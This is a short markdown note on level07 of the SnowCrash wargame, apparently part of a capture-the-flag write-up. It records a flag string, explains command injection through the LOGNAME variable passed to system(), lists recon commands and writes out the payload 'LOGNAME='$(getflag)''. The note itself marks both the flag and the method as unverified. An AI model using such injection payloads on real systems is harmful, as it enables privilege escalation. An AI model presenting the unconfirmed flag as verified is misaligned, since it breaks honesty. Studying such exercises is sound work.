<!-- STATUS: NOT YET RECOVERED FROM THIS VM -->
> **Status: pending verification.** This document records the *planned*
> mechanism and the recon steps to confirm it on the running VM. The flag in
> `../flag` has **not** been read from this VM yet and must not be presented as
> verified during the evaluation. Levels 00-05 are verified; see
> `../../STATUS.md`.

# level07 - `system()` via environment variable

## Flag

`fiumuikeil8rung8ahcuiperb`

## Method as stated in the recap

A C binary launches a script or command through `system()` using the `LOGNAME`
environment variable, without sanitising it. Command injection inside `LOGNAME`
runs `getflag`.

## Verification status: UNVERIFIED

No terminal output in the transcript for this level - no binary name, no
source, no payload, no result.

## To do

```bash
ls -la /opt/snowcrash/level07/
file /opt/snowcrash/level07/*
strings -a /opt/snowcrash/level07/* | grep -iE 'logname|system|getenv|getflag'
```

Then the payload shape, for the record:

```bash
LOGNAME='$(getflag)' ./<binary>
```

Record what the binary actually printed.
